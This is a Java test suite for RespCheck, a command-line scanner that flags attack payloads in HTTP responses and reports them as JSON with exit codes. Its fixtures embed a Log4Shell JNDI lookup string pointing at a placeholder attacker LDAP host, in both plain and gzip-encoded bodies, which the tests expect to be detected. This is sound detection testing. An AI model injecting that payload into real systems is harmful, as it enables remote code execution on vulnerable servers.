package com.intertraveler.respcheck.cli;

import com.fasterxml.jackson.databind.JsonNode;
import com.fasterxml.jackson.databind.ObjectMapper;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.io.TempDir;

import java.io.ByteArrayOutputStream;
import java.io.PrintStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.zip.GZIPOutputStream;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * CLI 的行为约定：退出码、JSON 结构、gzip 解码。
 */
class RespCheckCliTest {

    private static final ObjectMapper MAPPER = new ObjectMapper();

    /** 跑一次 CLI，拿到退出码与 stdout。 */
    private static Result invoke(String... args) throws Exception {
        PrintStream original = System.out;
        ByteArrayOutputStream buffer = new ByteArrayOutputStream();
        try {
            System.setOut(new PrintStream(buffer, true, "UTF-8"));
            int code = RespCheckCli.run(args);
            System.out.flush();
            return new Result(code, new String(buffer.toByteArray(), StandardCharsets.UTF_8));
        } finally {
            System.setOut(original);
        }
    }

    private static final class Result {
        final int code;
        final String output;

        Result(int code, String output) {
            this.code = code;
            this.output = output;
        }

        JsonNode json() throws Exception {
            return MAPPER.readTree(output);
        }
    }

    private static Path write(Path dir, String name, String content) throws Exception {
        Path path = dir.resolve(name);
        Files.write(path, content.getBytes(StandardCharsets.UTF_8));
        return path;
    }

    private static final String LOG4J_RESPONSE =
            "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n"
                    + "{\"msg\":\"${jndi:ldap://evil.example/a}\"}";

    private static final String ORDINARY_RESPONSE =
            "HTTP/1.1 200 OK\r\nServer: nginx/1.24.0\r\nContent-Type: application/json\r\n\r\n"
                    + "{\"code\":0,\"msg\":\"ok\",\"data\":{\"id\":88123,\"total\":59.9}}";

    @Test
    void detectsPayloadAndReportsFindingFields(@TempDir Path dir) throws Exception {
        Path response = write(dir, "resp.txt", LOG4J_RESPONSE);

        Result result = invoke("--response", response.toString());

        assertEquals(RespCheckCli.EXIT_FINDINGS, result.code);
        JsonNode root = result.json();
        assertEquals(1, root.get("findings").size());
        JsonNode finding = root.get("findings").get(0);
        assertEquals("RC-JVM-LOG4J-JNDI", finding.get("id").asText());
        assertEquals("response.body", finding.get("targets").get(0).asText());
        assertTrue(finding.get("match").asText().contains("jndi:ldap://"), finding.toString());
        assertTrue(finding.get("tags").toString().contains("CVE-2021-44228"), finding.toString());
        assertFalse(finding.get("description").asText().isEmpty());
        assertEquals(0, root.get("errors").size());
        assertEquals(1, root.get("summary").get("findings").asInt());
        assertEquals(0, root.get("summary").get("ruleErrors").asInt());
    }

    @Test
    void cleanTrafficReportsNoFindingsAndNoRuleErrors(@TempDir Path dir) throws Exception {
        Path response = write(dir, "resp.txt", ORDINARY_RESPONSE);

        Result result = invoke("--response", response.toString());

        assertEquals(RespCheckCli.EXIT_CLEAN, result.code);
        JsonNode summary = result.json().get("summary");
        assertEquals(0, summary.get("findings").asInt());
        assertEquals(0, summary.get("ruleErrors").asInt());
    }

    @Test
    void ordinaryTrafficExitsClean(@TempDir Path dir) throws Exception {
        Path response = write(dir, "resp.txt", ORDINARY_RESPONSE);

        Result result = invoke("--response", response.toString());

        assertEquals(RespCheckCli.EXIT_CLEAN, result.code);
        assertEquals(0, result.json().get("findings").size());
    }

    @Test
    void missingInputFileIsUsageError(@TempDir Path dir) throws Exception {
        Result result = invoke("--response", dir.resolve("nope.txt").toString());

        assertEquals(RespCheckCli.EXIT_USAGE, result.code);
    }

    @Test
    void unknownArgumentIsUsageError() throws Exception {
        Result result = invoke("--nope");

        assertEquals(RespCheckCli.EXIT_USAGE, result.code);
    }

    @Test
    void decodesGzipCompressedBody(@TempDir Path dir) throws Exception {
        ByteArrayOutputStream gzipped = new ByteArrayOutputStream();
        try (GZIPOutputStream out = new GZIPOutputStream(gzipped)) {
            out.write(("{\"msg\":\"${jndi:ldap://evil.example/a}\"}").getBytes(StandardCharsets.UTF_8));
        }
        byte[] body = gzipped.toByteArray();

        byte[] head = "HTTP/1.1 200 OK\r\nContent-Encoding: gzip\r\n\r\n".getBytes(StandardCharsets.UTF_8);
        byte[] message = new byte[head.length + body.length];
        System.arraycopy(head, 0, message, 0, head.length);
        System.arraycopy(body, 0, message, head.length, body.length);
        Path response = dir.resolve("gzipped.txt");
        Files.write(response, message);

        Result result = invoke("--response", response.toString());

        assertEquals(RespCheckCli.EXIT_FINDINGS, result.code);
        assertEquals(1, result.json().get("findings").size());
        assertTrue(result.output.contains("gzip-compressed body"), result.output);
    }

    @Test
    void externalRulesAreMergedOverBuiltins(@TempDir Path dir) throws Exception {
        Path rules = write(dir, "custom.yaml",
                "rules:\n"
                        + "  - id: RC-JVM-LOG4J-JNDI\n"
                        + "    description: 被外部规则改写的描述\n");
        Path response = write(dir, "resp.txt", LOG4J_RESPONSE);

        Result result = invoke("--response", response.toString(), "--rules", rules.toString());

        assertEquals(RespCheckCli.EXIT_FINDINGS, result.code);
        // 外部规则按 id 字段级合并：description 被覆盖，其余字段沿用内置
        assertEquals("被外部规则改写的描述",
                result.json().get("findings").get(0).get("description").asText());
    }
}
